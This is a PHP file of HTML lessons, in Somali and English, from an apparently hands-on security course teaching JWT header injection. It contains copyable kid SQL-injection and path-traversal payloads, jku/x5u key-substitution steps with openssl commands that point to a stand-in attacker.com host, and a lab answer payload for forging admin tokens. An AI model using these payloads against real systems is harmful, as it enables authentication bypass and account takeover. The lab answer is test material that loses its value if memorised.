<?php
$__lessons = [];

$__lessons['lesson'] = <<<'HTMLEND'
<div class="ls">
<h3>💉 JWT Header Injection</h3>
<p>JWT header parameters sida <code class="ci">kid</code>, <code class="ci">jku</code>, <code class="ci">x5u</code> waxay attacker-ka siiyaan attack surface. Server-ku header parameters-ka trusts = injection possible! kid = SQL injection, jku = SSRF, x5u = key substitution.</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Header Parameters</span><button class="cb-copy">⧉ Copy</button></div><pre><code>kid (Key ID):
  {"alg":"HS256","typ":"JWT","kid":"key-1"}
  Server looks up key by kid value
  → SQL Injection: kid = "' OR 1=1--"
  → Path Traversal: kid = "../../secret.txt"

jku (JWK Set URL):
  {"alg":"RS256","jku":"https://attacker.com/jwks.json"}
  Server fetches keys from jku URL!
  → SSRF: point to internal URL
  → Attacker JWK: server downloads attacker's public key!

x5u (X.509 URL):
  {"alg":"RS256","x5u":"https://attacker.com/cert.pem"}
  → Same as jku but for certificates</code></pre></div>
<div class="ls">
<h3>🎯 kid SQL Injection</h3>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">kid SQLi Attack</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Vulnerable code:
  key = db.query("SELECT key FROM keys WHERE id='" + kid + "'")
  
kid value injection:
  "' UNION SELECT 'hacked' --"
  
Result: key = "hacked"
Attacker signs token with "hacked" as secret!
Server verifies with "hacked" = MATCH!

Or: force NULL return:
  "' AND 1=2 --"  ← returns null key
  (if server accepts null key = any token valid!)</code></pre></div>
<div class="ls">
<h3>🌐 jku Header Attack</h3>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">jku Bypass</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Normal: {"jku":"https://trusted.com/jwks.json"}

Attack:
  1. Host your own JWKS on attacker.com:
     {"keys":[{"kty":"RSA","n":"your_n","e":"AQAB","kid":"evil"}]}
  
  2. Generate matching private key
  
  3. Forge JWT with jku pointing to your JWKS:
     {"alg":"RS256","jku":"https://attacker.com/jwks.json","kid":"evil"}
  
  4. Sign with YOUR private key
  
  5. Server fetches attacker.com/jwks.json
     Gets YOUR public key → Verifies with it
     → MATCH! Admin access!</code></pre></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Lab 8:</b> kid injection ama jku bypass isticmaal!</div></div>
HTMLEND;

$__lessons[1] = <<<'HTMLEND'
<div class="ls"><h3>📚 kid Parameter</h3>
<p>kid = Key ID. JWT header-ka ku jira si server-ka u sheegaan meesha key-ga laga helaa. SQL database, filesystem, ama config lookup. Attacker kid value-ka beddelaan = SQL injection ama path traversal!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">kid Attack</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Normal: {"kid": "key-1"}
  SQL: SELECT key FROM keys WHERE id='key-1'
  Result: real_secret_key

SQLi: {"kid": "' UNION SELECT 'mykey' -- "}
  SQL: SELECT key FROM keys WHERE id=''
       UNION SELECT 'mykey' --'
  Result: mykey (attacker controlled!)</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> key id — which key to use</div></div>
HTMLEND;

$__lessons[2] = <<<'HTMLEND'
<div class="ls"><h3>📚 jku Parameter</h3>
<p>jku = JWK Set URL. Server-ku URL-ka fetch garaa si uu keys-ka u helo. Attacker URL-ka beddelaan = server attacker server-ka fetch garaa (SSRF) = attacker keys-kiisa isticmaalaa!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">jku SSRF</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Normal:
  {"jku": "https://app.com/api/jwks.json"}
  Server fetches: app.com/api/jwks.json ✅

Attack:
  {"jku": "https://attacker.com/evil-jwks.json"}
  Server fetches: attacker.com/evil-jwks.json!
  Gets attacker's public key
  Verifies with attacker's key
  Attacker's token = VALID!</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> jwk set url — where to get keys</div></div>
HTMLEND;

$__lessons[3] = <<<'HTMLEND'
<div class="ls"><h3>📚 kid SQL Injection</h3>
<p>kid parameter SQL query-ga toos u dhex galaa marka sanitization jirin. SQL injection via JWT header = creative attack! Attacker-ku kid beddelaa si uu key-ga control garaa ama null u noqo.</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">SQL Injection Payloads</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Inject known value:
  kid = "' UNION SELECT 'secret' --"
  → key = "secret"
  → Sign token with "secret"!

Force null:
  kid = "' AND 1=0 --"
  → key = null
  → Some servers: null = any token valid!

Path traversal:
  kid = "../../dev/null"
  → key = "" (empty file)
  → Sign with empty string!</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> sql in kid field — injection</div></div>
HTMLEND;

$__lessons[4] = <<<'HTMLEND'
<div class="ls"><h3>📚 jku Bypass</h3>
<p>jku bypass steps: 1) Own JWKS server samee 2) RSA key pair generate 3) Public key JWKS format ku geli 4) JWT jku-ka bedel attacker.com 5) Private key-kaaga sign garei!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">jku Full Attack</span><button class="cb-copy">⧉ Copy</button></div><pre><code># Generate RSA key pair:
openssl genrsa -out private.pem 2048
openssl rsa -in private.pem -pubout -out public.pem

# Host JWKS at attacker.com/jwks.json:
{"keys":[{"kty":"RSA","n":"...","e":"AQAB","kid":"1"}]}

# Forge JWT:
header: {"alg":"RS256","jku":"https://attacker.com/jwks.json","kid":"1"}
payload: {"role":"admin"}
sign with: private.pem</code></pre></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Lab 8:</b> kid injection ama jku manipulation!</div></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> attacker controlled URL</div></div>
HTMLEND;

$__lessons['flag'] = <<<'HTMLEND'
<div class="ls">
<h3>🚩 Lab 8 — Flag Hel</h3>
<p>Casharaka waa dhammaatay! Hadda lab-ka fur, payload geli, flag-ka copy garei.</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Payload</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Header: {"kid":"'UNION SELECT 'secret'--"}
Sign token with secret = "secret"</code></pre></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Tallaabada:</b> Lab 8 → kid injection → controlled key → admin token!</div></div>
HTMLEND;

return $__lessons;